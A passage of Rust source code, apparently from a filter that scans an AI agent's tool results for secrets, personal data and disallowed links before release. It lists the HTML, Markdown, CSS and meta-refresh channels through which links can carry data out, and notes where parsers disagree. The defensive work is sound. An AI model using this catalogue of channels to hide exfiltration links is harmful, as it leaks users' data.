    }

    earliest.map_or(0, |start| {
        tail.len().saturating_sub(start).min(LINK_TAIL_MAX_BYTES)
    })
}

/// Scans a whole tool result before any byte is released to the agent
/// (`INS-246`).
#[must_use]
pub fn scan_whole_tool_result(
    content: &str,
    allowed_link_hosts: Option<&BTreeSet<String>>,
) -> Option<StreamFindingKind> {
    if let Some(finding) = scan_prose_for_findings(content) {
        return Some(finding);
    }
    let hosts = allowed_link_hosts?;
    let mut tail = String::new();
    let mut html_state = HtmlTagState::default();
    check_link_chunk(&mut tail, &mut html_state, content, hosts)
        .or_else(|| link_finding(&tail, html_state, hosts, true))
}

fn scan_prose_for_findings(text: &str) -> Option<StreamFindingKind> {
    if let Some((detector_id, _)) = detect_secrets(text).into_iter().next() {
        return Some(StreamFindingKind::Secret {
            detector_id: detector_id.to_owned(),
        });
    }
    if let Some((detector_id, _)) = detect_pii(text).into_iter().next() {
        return Some(StreamFindingKind::PersonalData {
            detector_id: detector_id.to_owned(),
        });
    }
    None
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum LinkSyntax {
    HtmlAttr,
    MarkdownDest,
    Autolink,
    CssUrl,
    /// A value the markup that carried it has already decoded: a CSS string
    /// or `url()` with its escapes resolved, a URL from a refresh `content`,
    /// or a destination inside a decoded `srcdoc` document. It is spelled as
    /// an HTML attribute value is.
    Decoded,
    /// Markup the filter cannot read with certainty. `value` names it, and the
    /// candidate is a finding wherever it appears.
    Refused,
}

/// A destination and the offset of the markup that introduced it. An unfinished
/// destination still matters when it is empty (e.g. whitespace after an opener).
struct LinkCandidate<'a> {
    start: usize,
    hold_start: usize,
    value: Cow<'a, str>,
    complete: bool,
    syntax: LinkSyntax,
}

impl LinkCandidate<'_> {
    /// A candidate that is a finding as it stands, naming `reason`.
    const fn refused(start: usize, hold_start: usize, reason: &'static str) -> Self {
        Self {
            start,
            hold_start,
            value: Cow::Borrowed(reason),
            complete: true,
            syntax: LinkSyntax::Refused,
        }
    }
}

/// Finding reported when one link scan would exceed its work budget.
const LINK_SCAN_BUDGET_FINDING: &str = "link_scan_budget";

/// Work one link scan may still spend (finding 11): every step whose cost is
/// the length of a candidate value, a decoded view or a nested document is
/// charged here, and a scan that runs out fails closed. The budget is linear
/// in the window, so one scan is too.
struct LinkScanBudget {
    remaining: usize,
    exhausted: bool,
}

impl LinkScanBudget {
    fn for_window(len: usize) -> Self {
        Self {
            remaining: len
                .saturating_mul(LINK_SCAN_WORK_PER_BYTE)
                .saturating_add(LINK_SCAN_WORK_SLACK),
            exhausted: false,
        }
    }

    /// Spends `bytes` of work; `false`, from then on, once the budget is gone.
    fn charge(&mut self, bytes: usize) -> bool {
        match self.remaining.checked_sub(bytes) {
            Some(rest) if !self.exhausted => {
                self.remaining = rest;
                true
            }
            Some(_) | None => {
                self.remaining = 0;
                self.exhausted = true;
                false
            }
        }
    }
}

fn markdown_destination(text: &str) -> (&str, bool) {
    let trimmed = text.trim_start();
    if let Some(angled) = trimmed.strip_prefix('<') {
        return angled
            .split_once('>')
            .map_or((angled, false), |(url, _)| (url, true));
    }
    match trimmed.find(|c: char| c.is_whitespace() || c == ')') {
        Some(end) => (trimmed.get(..end).unwrap_or(""), true),
        None => (trimmed, false),
    }
}

/// Where the tag hypotheses of [`HtmlTagState`] place tags in a text. Each span
/// is `(start, end, tag_start)`: a byte range and the offset at which the
/// enclosing run of tags began (`0` when it began before the text).
struct HtmlTagIndex {
    /// Ranges in which some hypothesis is inside a tag.
    open_tag_spans: Vec<(usize, usize, usize)>,
    /// Ranges in which some hypothesis is inside a tag and outside a quoted
    /// attribute value, so an attribute name can start there.
    attr_name_spans: Vec<(usize, usize, usize)>,
    /// Start of a tag, or of a `<` or `</` that may become one, still open at
    /// the end of the text.
    trailing_unclosed_tag_start: Option<usize>,
    /// Some hypothesis was inside a tag before the text began, so the run of
    /// tags at offset `0` may have started earlier.
    open_at_start: bool,
    /// Length of the indexed text.
    len: usize,
}

impl HtmlTagIndex {
    fn enclosing_open_tag(&self, pos: usize) -> Option<usize> {
        find_span(&self.open_tag_spans, pos)
    }

    /// The run of tags that holds `pos`. Every hypothesis's tag around `pos`
    /// lies inside it.
    fn tag_run(&self, pos: usize) -> Option<TagRun> {
        let idx = self
            .open_tag_spans
            .partition_point(|&(start, _, _)| start <= pos);
        let &(start, end, _) = idx
            .checked_sub(1)
            .and_then(|i| self.open_tag_spans.get(i))?;
        (pos >= start && pos < end).then_some(TagRun {
            start,
            end,
            closed: end < self.len,
            began_inside: start > 0 || !self.open_at_start,
        })
    }

    fn enclosing_attr_tag(&self, pos: usize) -> Option<usize> {
        find_span(&self.attr_name_spans, pos)
    }
}

/// A run of tags found by [`HtmlTagIndex::tag_run`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct TagRun {
    start: usize,
    end: usize,
    /// Every hypothesis has left the tag before the end of the text.
    closed: bool,
    /// The run did not start before the text began.
    began_inside: bool,
}

fn find_span(spans: &[(usize, usize, usize)], pos: usize) -> Option<usize> {
    let idx = spans.partition_point(|&(start, _, _)| start <= pos);
    let &(start, end, tag_start) = idx.checked_sub(1).and_then(|i| spans.get(i))?;
    (pos >= start && pos < end).then_some(tag_start)
}

fn index_html_tags(text: &str, initial_state: HtmlTagState) -> HtmlTagIndex {
    let bytes = text.as_bytes();
    let mut state = initial_state;
    let mut open_tag_spans = Vec::new();
    let mut attr_name_spans = Vec::new();

    // Start of the current run of live hypotheses.
    let mut tag_start: Option<usize> = state.in_tag().then_some(0);
    // Start of the current attribute-name range and the tag run it belongs to.
    let mut attr_start: Option<(usize, usize)> = None;

    for (idx, &byte) in bytes.iter().enumerate() {
        let was_in_tag = state.in_tag();
        // The first letter of a tag name is included, as it always was.
        let attr_name_may_start = state.outside_quoted_value() || state.starts_tag_name(byte);
        let lt_offset = if state.after_lt_slash { 2 } else { 1 };
        state.step(byte);

        if !was_in_tag && state.in_tag() {
            tag_start = Some(idx.saturating_sub(lt_offset));
        }
        match (attr_name_may_start, attr_start) {
            (true, None) => attr_start = Some((idx, tag_start.unwrap_or(idx))),
            (false, Some((start, run_start))) => {
                attr_name_spans.push((start, idx, run_start));
                attr_start = None;
            }
            (true, Some(_)) | (false, None) => {}
        }
        if was_in_tag
            && !state.in_tag()
            && let Some(start) = tag_start.take()
            && start < idx
        {
            open_tag_spans.push((start, idx, start));
        }
    }

    let len = bytes.len();
    if let Some((start, run_start)) = attr_start
        && start < len
    {
        attr_name_spans.push((start, len, run_start));
    }
    if let Some(start) = tag_start
        && start < len
    {
        open_tag_spans.push((start, len, start));
    }

    let trailing_unclosed_tag_start = if state.in_tag() {
        tag_start
    } else if state.after_lt {
        Some(len.saturating_sub(1))
    } else if state.after_lt_slash {
        Some(len.saturating_sub(2))
    } else {
        None
    };

    HtmlTagIndex {
        open_tag_spans,
        attr_name_spans,
        trailing_unclosed_tag_start,
        open_at_start: initial_state.in_tag(),
        len,
    }
}

/// How the text after an attribute name reads as that attribute's value.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum AttrValue {
    /// No `=` follows the name: the attribute has no value, or the name is
    /// only the start of a longer one.
    Absent,
    /// Only whitespace follows the name so far; a later chunk may bring `=`.
    Pending,
    /// A value of `len` bytes at `offset`; `complete` once its end was seen.
    Present {
        offset: usize,
        len: usize,
        complete: bool,
    },
}

/// Reads the value of the attribute whose name ends at `after_name`, as the
/// tokenizer does from the after-attribute-name state: optional whitespace,
/// `=`, optional whitespace, then a quoted value up to the matching quote or an
/// unquoted value up to whitespace or `>`. `is_whitespace` chooses what counts
/// as whitespace.
fn read_attr_value(text: &str, after_name: usize, is_whitespace: fn(char) -> bool) -> AttrValue {
    let tail = text.get(after_name..).unwrap_or("");
    let after_ws = tail.trim_start_matches(is_whitespace);
    let Some(after_equals) = after_ws.strip_prefix('=') else {
        return if after_ws.is_empty() {
            AttrValue::Pending
        } else {
            AttrValue::Absent
        };
    };
    let value = after_equals.trim_start_matches(is_whitespace);
    let offset = text.len().saturating_sub(value.len());
    match value.chars().next() {
        Some(quote @ ('\'' | '"')) => {
            let quoted = value.get(1..).unwrap_or("");
            let end = quoted.find(quote);
            AttrValue::Present {
                offset: offset.saturating_add(1),
                len: end.unwrap_or(quoted.len()),
                complete: end.is_some(),
            }
        }
        _ => {
            let end = value.find(|c: char| is_whitespace(c) || c == '>');
            AttrValue::Present {
                offset,
                len: end.unwrap_or(value.len()),
                complete: end.is_some(),
            }
        }
    }
}

/// Pushes one candidate per whitespace-separated token of a URL-list attribute
/// value (`ping`, and `srcset` read the way the HTML image-candidate parser
/// reads it: a URL is a run of non-whitespace, minus the commas around it).
fn push_url_list_tokens<'a>(
    candidates: &mut Vec<LinkCandidate<'a>>,
    hold_start: usize,
    value_offset: usize,
    raw_value: &'a str,
    attr_complete: bool,
    is_whitespace: fn(char) -> bool,
    trim_commas: bool,
) {
    let mut cursor = 0usize;
    let mut pushed = false;
    while cursor < raw_value.len() {
        let rem = raw_value.get(cursor..).unwrap_or("");
        let trimmed = rem.trim_start_matches(is_whitespace);
        cursor = cursor.saturating_add(rem.len().saturating_sub(trimmed.len()));
        if trimmed.is_empty() {
            break;
        }
        let token_len = trimmed.find(is_whitespace).unwrap_or(trimmed.len());
        let token = trimmed.get(..token_len).unwrap_or("");
        let token_offset = value_offset.saturating_add(cursor);
        cursor = cursor.saturating_add(token_len);
        let at_end = cursor >= raw_value.len();
        candidates.push(LinkCandidate {
            start: token_offset,
            hold_start: if pushed { token_offset } else { hold_start },
            value: Cow::Borrowed(if trim_commas {
                token.trim_matches(',')
            } else {
                token
            }),
            complete: !at_end || attr_complete,
            syntax: LinkSyntax::HtmlAttr,
        });
        pushed = true;
    }
}

/// How the value of a link attribute is read.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum AttrKind {
    /// One URL.
    Url,
    /// URLs separated by whitespace (`ping`).
    UrlList,
    /// Image candidates (`srcset`, and `imagesrcset` on a preload `link`).
    Srcset,
    /// A SMIL value list separated by semicolons (`values`).
    Values,
    /// An HTML document (`srcdoc`), decoded and scanned again.
    Srcdoc,
    /// A refresh declaration (`content` on `meta http-equiv=refresh`), and
    /// what the tag that holds it says about it. The table below lists it as
    /// [`RefreshTag::Refresh`]; each occurrence is read from its own tag.
    Refresh(RefreshTag),
}

/// What the tag that holds a `content` attribute says about it.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum RefreshTag {
    /// The tag names `http-equiv`, or not all of it is in the window: a
    /// refresh URL in `content` is checked.
    Refresh,
    /// The tag is still open and has not named `http-equiv` so far: a refresh
    /// URL in `content` is held until the tag closes.
    Undecided,
    /// The tag closed without naming `http-equiv`, so `content` is text.
    Plain,
}

/// Reads [`RefreshTag`] for the `content` attribute at `name_start`. Every tag
/// hypothesis's tag lies inside the run of tags searched, so a refresh is never
/// missed; a run that merely mentions `http-equiv` errs toward one.
fn refresh_tag(
    lower: &str,
    html_index: &HtmlTagIndex,
    name_start: usize,
    budget: &mut LinkScanBudget,
) -> RefreshTag {
    let Some(run) = html_index.tag_run(name_start) else {
        return RefreshTag::Refresh;
    };
    let tag = lower.get(run.start..run.end).unwrap_or_default();
    if !budget.charge(tag.len()) || tag.contains("http-equiv") {
        return RefreshTag::Refresh;
    }
    match (run.closed, run.began_inside) {
        (true, true) => RefreshTag::Plain,
        (false, true | false) => RefreshTag::Undecided,
        // The start of the tag has left the window: whether it named
        // `http-equiv` is unknown.
        (true, false) => RefreshTag::Refresh,
    }
}

/// Attributes whose value a renderer fetches, navigates to, or renders as a
/// document of its own. SMIL `to`, `from`, `by` and `values` set `href` when
/// an animation's `attributeName` names it; they are checked on every element,
/// which errs toward a URL. `content` is read as a refresh declaration in any
/// tag that names `http-equiv`, whatever its value (review finding 3).
const LINK_ATTRIBUTES: &[(&str, AttrKind)] = &[
    ("xlink:href", AttrKind::Url),
    ("formaction", AttrKind::Url),
    ("background", AttrKind::Url),
    ("imagesrcset", AttrKind::Srcset),
    ("manifest", AttrKind::Url),
    ("content", AttrKind::Refresh(RefreshTag::Refresh)),
    ("srcset", AttrKind::Srcset),
    ("srcdoc", AttrKind::Srcdoc),
    ("poster", AttrKind::Url),
    ("action", AttrKind::Url),
    ("values", AttrKind::Values),
    ("href", AttrKind::Url),
    ("from", AttrKind::Url),
    ("src", AttrKind::Url),
    ("data", AttrKind::Url),
    ("cite", AttrKind::Url),
    ("ping", AttrKind::UrlList),
    ("to", AttrKind::Url),
    ("by", AttrKind::Url),
];

/// Where a link attribute sits: how it is read, the offset of its name, and
/// the offset of the run of tags that holds it.
#[derive(Debug, Clone, Copy)]
struct AttrSite {
    kind: AttrKind,
    name_start: usize,
    tag_start: usize,
}

impl AttrSite {
    /// The candidate of a value that has not been seen in full. It is held,
    /// and `link_finding` fails closed on it once the attribute name is about
    /// to leave the link window, since later bytes could no longer be tied to
    /// the attribute.
    const fn unfinished(self) -> LinkCandidate<'static> {
        LinkCandidate {
            start: self.name_start,
            hold_start: self.tag_start,
            value: Cow::Borrowed(""),
            complete: false,
            syntax: LinkSyntax::HtmlAttr,
        }
    }
}

/// Pushes the candidates of one reading of a link attribute's value.
fn push_link_attribute<'a>(
    candidates: &mut Vec<LinkCandidate<'a>>,
    text: &'a str,
    site: AttrSite,
    value: AttrValue,
    depth: usize,
    budget: &mut LinkScanBudget,
) {
    let (offset, len, complete) = match value {
        AttrValue::Absent => return,
        AttrValue::Pending => {
            // Bound whitespace before '=' just like whitespace after '='.
            candidates.push(site.unfinished());
            return;
        }
        AttrValue::Present {
            offset,
            len,
            complete,
        } => (offset, len, complete),
    };
    let extracted = text
        .get(offset..offset.saturating_add(len))
        .unwrap_or_default();
    if !budget.charge(extracted.len()) {
        return;
    }
    match site.kind {
        AttrKind::Url => {
            candidates.push(LinkCandidate {
                value: Cow::Borrowed(extracted),
                complete,
                ..site.unfinished()
            });
            return;
        }
        AttrKind::Values | AttrKind::Srcset | AttrKind::UrlList => {
            push_list_candidates(candidates, site, offset, extracted, complete);
            if extracted.contains('&') {
                // The tokenizer decodes the value before the list is split, so
                // an encoded comma, space or semicolon separates items too.
                let decoded = decode_references(extracted, complete);
                if !budget.charge(decoded.text.len()) {
                    return;
                }
                let mut items = Vec::new();
                push_list_candidates(&mut items, site, 0, &decoded.text, complete);
                candidates.extend(items.into_iter().map(|item| LinkCandidate {
                    value: Cow::Owned(item.value.into_owned()),
                    complete: item.complete,
                    syntax: LinkSyntax::Decoded,
                    ..site.unfinished()
                }));
            }
        }
        AttrKind::Srcdoc => {
            push_srcdoc_candidates(candidates, site, extracted, complete, depth, budget);
        }
        AttrKind::Refresh(tag) => {
            push_refresh_candidates(candidates, site, extracted, complete, tag);
            return;
        }
    }
    if !complete {
        // EM-02d: an unfinished list or document keeps a candidate anchored at
        // the attribute name (see `AttrSite::unfinished`).
        candidates.push(site.unfinished());
    }
}

/// Pushes the items of a list-valued attribute (`srcset`, `ping`, SMIL
/// `values`) whose value is `value`, found at `value_offset`.
fn push_list_candidates<'a>(
    candidates: &mut Vec<LinkCandidate<'a>>,
    site: AttrSite,
    value_offset: usize,
    value: &'a str,
    complete: bool,
) {
    match site.kind {
        AttrKind::Values => {
            // SMIL splits the list at semicolons. The whole value is checked
            // as well, in case a renderer does not split it.
            candidates.push(LinkCandidate {
                value: Cow::Borrowed(value),
                complete,
                ..site.unfinished()
            });
            let mut items = value.split(';').peekable();
            while let Some(item) = items.next() {
                let is_last = items.peek().is_none();
                let item = item.trim_matches(is_html_whitespace);
                if !item.is_empty() {
                    candidates.push(LinkCandidate {
                        value: Cow::Borrowed(item),
                        complete: complete || !is_last,
                        ..site.unfinished()
                    });
                }
            }
        }
        AttrKind::Srcset | AttrKind::UrlList => {
            // `srcset` and `ping` carry several URLs. Renderers disagree on
            // where one ends, so every reading is checked (`EM-02d`):
            // comma-separated items, and whitespace-separated tokens under both
            // HTML and Unicode whitespace.
            let is_srcset = site.kind == AttrKind::Srcset;
            if is_srcset {
                push_srcset_candidates(
                    candidates,
                    site.name_start,
                    site.tag_start,
                    value_offset,
                    value,
                    complete,
                );
            }
            for is_whitespace in [is_html_whitespace as fn(char) -> bool, char::is_whitespace] {
                push_url_list_tokens(
                    candidates,
                    site.tag_start,
                    value_offset,
                    value,
                    complete,
                    is_whitespace,
                    is_srcset,
                );
            }
        }
        AttrKind::Url | AttrKind::Srcdoc | AttrKind::Refresh(_) => {}
    }
}

fn push_srcset_candidates<'a>(
    candidates: &mut Vec<LinkCandidate<'a>>,
    attr_start: usize,
    hold_start: usize,
    value_offset: usize,
    raw_value: &'a str,
    attr_complete: bool,
) {
    let parts: Vec<&'a str> = raw_value.split(',').collect();
    let last_idx = parts.len().saturating_sub(1);
    let mut cursor = value_offset;
    for (idx, part) in parts.into_iter().enumerate() {
        let part_start = cursor;
        cursor = cursor.saturating_add(part.len()).saturating_add(1);
        let trimmed = part.trim_start();
        let leading_ws = part.len().saturating_sub(trimmed.len());
        let item_start = part_start.saturating_add(leading_ws);
        let is_last = idx == last_idx;
        if trimmed.is_empty() {
            if is_last && !attr_complete {
                candidates.push(LinkCandidate {
                    start: attr_start,
                    hold_start: hold_start.min(part_start),
                    value: Cow::Borrowed(""),
                    complete: false,
                    syntax: LinkSyntax::HtmlAttr,
                });
            }
            continue;
        }
        match trimmed.find(char::is_whitespace) {
            Some(ws_pos) => {
                candidates.push(LinkCandidate {
                    start: item_start,
                    hold_start: item_start,
                    value: Cow::Borrowed(trimmed.get(..ws_pos).unwrap_or("")),
                    complete: true,
                    syntax: LinkSyntax::HtmlAttr,
                });
            }
            None => {
                candidates.push(LinkCandidate {
                    start: item_start,
                    hold_start: if idx == 0 { hold_start } else { item_start },
                    value: Cow::Borrowed(trimmed),
                    complete: !is_last || attr_complete,
                    syntax: LinkSyntax::HtmlAttr,
                });
            }
        }
    }
}

/// Pushes the candidates of a `srcdoc` document (review finding 3). Its value
/// is decoded as the tokenizer decodes any attribute value, entities included,
/// and the result is scanned as HTML in its own right. Every candidate found
/// there is anchored at the attribute, so it is held while the tag is open and
/// fails closed with it.
fn push_srcdoc_candidates<'a>(
    candidates: &mut Vec<LinkCandidate<'a>>,
    site: AttrSite,
    raw: &str,
    complete: bool,
    depth: usize,
    budget: &mut LinkScanBudget,
) {
    if depth >= MAX_SRCDOC_DEPTH {
        candidates.push(LinkCandidate::refused(
            site.name_start,
            site.tag_start,
            "nested_srcdoc",
        ));
        return;
    }
    let document = decode_references(raw, complete);
    if !budget.charge(document.text.len()) {
        return;
    }
    let inner_index = index_html_tags(&document.text, HtmlTagState::default());
    let mut inner = Vec::new();
    // The document's own partial openers do not matter: while the value is
    // unfinished the tag that holds it is held whole.
    let _inner_partial_opener = push_link_candidates(
        &mut inner,
        &document.text,
        &inner_index,
        complete,
        depth.saturating_add(1),
        budget,
    );
    candidates.extend(inner.into_iter().map(|candidate| LinkCandidate {
        start: site.name_start,
        hold_start: site.tag_start,
        value: Cow::Owned(candidate.value.into_owned()),
        // A finished value is the whole document: what is still open in it
        // stays as it is.
        complete: candidate.complete || complete,
        syntax: candidate.syntax,
    }));
}

/// Pushes the URL a `meta http-equiv=refresh` declaration in a `content`
/// value navigates to (review finding 3). The value is decoded, then parsed
/// with or without `url=` as a browser parses it; a value that may still turn
/// into a refresh, or whose tag may still name `http-equiv`, is held.
fn push_refresh_candidates(
    candidates: &mut Vec<LinkCandidate<'_>>,
    site: AttrSite,
    raw: &str,
    complete: bool,
    tag: RefreshTag,
) {
    if tag == RefreshTag::Plain {
        return;
    }
    let content = decode_references(raw, complete);
    let stable = content.text.get(..content.stable_len).unwrap_or_default();
    match (refresh_target(stable), tag) {
        (RefreshTarget::NotARefresh, _) => {}
        (RefreshTarget::Undetermined, _) => {
            if !complete {
                candidates.push(site.unfinished());
            }
        }
        (RefreshTarget::Url { .. }, RefreshTag::Undecided | RefreshTag::Plain) => {
            candidates.push(site.unfinished());
        }
        (RefreshTarget::Url { url, closed }, RefreshTag::Refresh) => {
            candidates.push(LinkCandidate {
                value: Cow::Owned(url.to_owned()),
                complete: complete || closed,
                syntax: LinkSyntax::Decoded,
                ..site.unfinished()
            });
        }
    }
}

/// What a refresh declaration navigates to.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum RefreshTarget<'a> {
    /// The value is not a refresh declaration, or refreshes the same page.
    NotARefresh,
    /// More of the value is needed to tell.
    Undetermined,
    /// A URL; `closed` once a closing quote has ended it.
    Url { url: &'a str, closed: bool },
}

/// Parses `input` with the WHATWG shared declarative refresh steps: a delay of
/// digits and full stops, a `;`, `,` or whitespace, then a URL, optionally
/// after `url=` and optionally quoted. A value that has ended is final: for
/// it, [`RefreshTarget::Undetermined`] means no URL.
fn refresh_target(input: &str) -> RefreshTarget<'_> {
    let bytes = input.as_bytes();
    let skip_whitespace = |from: usize| {
        from.saturating_add(
            bytes
                .get(from..)
                .unwrap_or_default()
                .iter()
                .take_while(|&&b| is_html_whitespace_byte(b))
                .count(),
        )
    };
    let count_from = |from: usize, accept: fn(&u8) -> bool| {
        bytes
            .get(from..)
            .unwrap_or_default()
            .iter()
            .take_while(|b| accept(b))
            .count()
    };

    let mut pos = skip_whitespace(0);
    let delay_digits = count_from(pos, u8::is_ascii_digit);
    if delay_digits == 0 {
        match bytes.get(pos) {
            None => return RefreshTarget::Undetermined,
            Some(b'.') => {}
            Some(_) => return RefreshTarget::NotARefresh,
        }
    }
    pos = pos.saturating_add(delay_digits);
    pos = pos.saturating_add(count_from(pos, |b| b.is_ascii_digit() || *b == b'.'));
    match bytes.get(pos) {
        None => return RefreshTarget::Undetermined,
        Some(&b) if b == b';' || b == b',' || is_html_whitespace_byte(b) => {}
        Some(_) => return RefreshTarget::NotARefresh,
    }
    pos = skip_whitespace(pos);
    if matches!(bytes.get(pos), Some(b';' | b',')) {
        pos = pos.saturating_add(1);
    }
    pos = skip_whitespace(pos);
    let url_start = pos;
    let Some(&first) = bytes.get(url_start) else {
        return RefreshTarget::Undetermined;
    };

    // `url=`, in any case and with whitespace around `=`, may precede the URL.
    // If it is incomplete, the URL is the whole rest, unquoted.
    let quote_check_at = if first.eq_ignore_ascii_case(&b'u') {
        let mut at = url_start.saturating_add(1);
        let mut matched = true;
        for expected in *b"rl" {
            match bytes.get(at) {
                None => return RefreshTarget::Undetermined,
                Some(b) if b.eq_ignore_ascii_case(&expected) => at = at.saturating_add(1),
                Some(_) => {
                    matched = false;
                    break;
                }
            }
        }
        if matched {
            at = skip_whitespace(at);
            match bytes.get(at) {
                None => return RefreshTarget::Undetermined,
                Some(b'=') => Some(skip_whitespace(at.saturating_add(1))),
                Some(_) => None,
            }
        } else {
            None
        }
    } else {
        Some(url_start)
    };
    let Some(at) = quote_check_at else {
        return RefreshTarget::Url {
            url: input.get(url_start..).unwrap_or_default(),
            closed: false,
        };
    };
    match bytes.get(at) {
        None => RefreshTarget::Undetermined,
        Some(&quote @ (b'\'' | b'"')) => {
            let rest = input.get(at.saturating_add(1)..).unwrap_or_default();
            match rest.find(char::from(quote)) {
                Some(end) => RefreshTarget::Url {
                    url: rest.get(..end).unwrap_or_default(),
                    closed: true,
                },
                None => RefreshTarget::Url {
                    url: rest,
                    closed: false,
                },
            }
        }
        Some(_) => RefreshTarget::Url {
            url: input.get(at..).unwrap_or_default(),
            closed: false,
        },
    }
}

/// Everything one scan of a link window found.
struct LinkScan<'a> {
    html_index: HtmlTagIndex,
    candidates: Vec<LinkCandidate<'a>>,
    /// Earliest offset from which the end of the window may still become a
    /// CSS opener once more bytes arrive.
    partial_css_opener: Option<usize>,
    /// What the scan may still spend evaluating its candidates.
    budget: LinkScanBudget,
}

/// Finds every link candidate in `text`, a link window whose tag state at its
/// start is `base_html_state`. `final_text` says no byte follows `text`, so a
/// character reference or CSS escape at its end cannot grow.
fn scan_links(text: &str, base_html_state: HtmlTagState, final_text: bool) -> LinkScan<'_> {
    let mut budget = LinkScanBudget::for_window(text.len());
    let html_index = index_html_tags(text, base_html_state);
    let mut candidates = Vec::new();
    let partial_css_opener = push_link_candidates(
        &mut candidates,
        text,
        &html_index,
        final_text,
        0,
        &mut budget,
    );
    if budget.exhausted {
        candidates.push(LinkCandidate::refused(0, 0, LINK_SCAN_BUDGET_FINDING));
    }
    LinkScan {
        html_index,
        candidates,
        partial_css_opener,
        budget,
    }
}

/// Pushes the candidates of `text`, at `depth` levels of `srcdoc` nesting, and
/// returns where a CSS opener may still be forming at its end.
fn push_link_candidates<'a>(
    candidates: &mut Vec<LinkCandidate<'a>>,
    text: &'a str,
    html_index: &HtmlTagIndex,
    final_text: bool,
    depth: usize,
    budget: &mut LinkScanBudget,
) -> Option<usize> {
    push_markdown_candidates(candidates, text, budget);
    push_autolink_candidates(candidates, text);
    let lower = text.to_ascii_lowercase();
    push_attribute_candidates(candidates, text, &lower, html_index, depth, budget);
    push_raw_css_candidates(candidates, text, &lower, html_index, budget);
    push_css_candidates(candidates, text, html_index, final_text, budget)
}

fn push_markdown_candidates<'a>(
    candidates: &mut Vec<LinkCandidate<'a>>,
    text: &'a str,
    budget: &mut LinkScanBudget,
) {
    let mut markers: Vec<(usize, usize)> = text
        .match_indices("](")
        .chain(text.match_indices("]:"))
        .map(|(start, marker)| (start, marker.len()))
        .collect();
    markers.sort_unstable();
    // The opening `[` is the last one on the marker's line. One forward pass
    // finds it for every marker (finding 11: searching back from each marker
    // was quadratic in the window).
    let bytes = text.as_bytes();
    let mut cursor = 0usize;
    let mut open_bracket: Option<usize> = None;
    for (start, marker_len) in markers {
        while cursor < start {
            match bytes.get(cursor) {
                Some(b'[') => open_bracket = Some(cursor),
                Some(b'\n' | b'\r') => open_bracket = None,
                _ => {}
            }
            cursor = cursor.saturating_add(1);
        }
        // The reference's destination may start on the following line.
        let tail = text.get(start.saturating_add(marker_len)..).unwrap_or("");
        let (value, complete) = markdown_destination(tail);
        if !budget.charge(value.len()) {
            return;
        }
        candidates.push(LinkCandidate {
            start,
            hold_start: open_bracket.unwrap_or(start),
            value: Cow::Borrowed(value),
            complete,
            syntax: LinkSyntax::MarkdownDest,
        });
    }
}

/// CommonMark URI autolinks contain a scheme and no whitespace or angle
/// brackets. HTML tags (including anchors) are handled by the attribute scan.
fn push_autolink_candidates<'a>(candidates: &mut Vec<LinkCandidate<'a>>, text: &'a str) {
    for (start, _) in text.match_indices('<') {
        let tail = text.get(start.saturating_add(1)..).unwrap_or("");
        // Each search stops at the next `<`, so together they read the text once.
        let end = tail.find(|c: char| c == '<' || c == '>' || c.is_whitespace());
        let value = tail.get(..end.unwrap_or(tail.len())).unwrap_or("");
        if url_scheme(value).is_some() {
            candidates.push(LinkCandidate {
                start,
                hold_start: start,
                value: Cow::Borrowed(value),
                complete: end.is_some(),
                syntax: LinkSyntax::Autolink,
            });
        }
    }
}

/// HTML link attributes. A name counts wherever some tag hypothesis is outside
/// a quoted value (see `HtmlTagState`). Its value is read with HTML whitespace,
/// as a browser reads it, and with Unicode whitespace, as a lenient renderer
/// might; both readings are checked when they differ (`EM-02d`).
fn push_attribute_candidates<'a>(
    candidates: &mut Vec<LinkCandidate<'a>>,
    text: &'a str,
    lower: &str,
    html_index: &HtmlTagIndex,
    depth: usize,
    budget: &mut LinkScanBudget,
) {
    for &(attribute, kind) in LINK_ATTRIBUTES {
        for (start, _) in lower.match_indices(attribute) {
            if budget.exhausted {
                return;
            }
            let Some(tag_start) = html_index.enclosing_attr_tag(start) else {
                continue;
            };
            if text
                .get(..start)
                .and_then(|prefix| prefix.chars().next_back())
                .is_some_and(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | ':'))
            {
                continue;
            }
            let kind = if let AttrKind::Refresh(_) = kind {
                AttrKind::Refresh(refresh_tag(lower, html_index, start, budget))
            } else {
                kind
            };
            let site = AttrSite {
                kind,
                name_start: start,
                tag_start,
            };
            let after_attr_pos = start.saturating_add(attribute.len());
            let html_reading = read_attr_value(text, after_attr_pos, is_html_whitespace);
            let unicode_reading = read_attr_value(text, after_attr_pos, char::is_whitespace);
            push_link_attribute(candidates, text, site, html_reading, depth, budget);
            if unicode_reading != html_reading {
                push_link_attribute(candidates, text, site, unicode_reading, depth, budget);
            }
        }
    }
}

/// CSS `url(...)` and `@import "..."` as they are spelled in the raw text
/// (`style="background:url(...)"`, `<style>`). A destination with backslashes
/// is checked both CSS-unescaped and as written (`NTG-SWARM-013`); the decoded
/// readings are in `push_css_candidates`.
fn push_raw_css_candidates<'a>(
    candidates: &mut Vec<LinkCandidate<'a>>,
    text: &'a str,
    lower: &str,
    html_index: &HtmlTagIndex,
    budget: &mut LinkScanBudget,
) {
    for (start, _) in lower.match_indices("url(") {
        if text
            .get(..start)
            .and_then(|prefix| prefix.chars().next_back())
            .is_some_and(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_'))
        {
            continue;
        }
        let inner = text
            .get(start.saturating_add(4)..)
            .unwrap_or("")
            .trim_start();
        let (value, end) = match inner.chars().next() {
            Some(quote @ ('\'' | '"')) => {
                let quoted = inner.get(1..).unwrap_or("");
                (quoted, quoted.find(quote))
            }
            _ => (inner, find_unquoted_css_url_end(inner)),
        };
        let value = value.get(..end.unwrap_or(value.len())).unwrap_or("");
        if !budget.charge(value.len()) {
            return;
        }
        let hold_start = html_index.enclosing_open_tag(start).unwrap_or(start);
        candidates.push(LinkCandidate {
            start,
            hold_start,
            value: Cow::Borrowed(value),
            complete: end.is_some(),
            syntax: LinkSyntax::CssUrl,
        });
    }

    // `@import url(...)` is caught above.
    for (start, _) in lower.match_indices("@import") {
        let after = text.get(start.saturating_add(7)..).unwrap_or("");
        if !after.is_empty() && !after.starts_with(char::is_whitespace) {
            continue;
        }
        let trimmed = after.trim_start();
        if let Some(quote @ ('\'' | '"')) = trimmed.chars().next() {
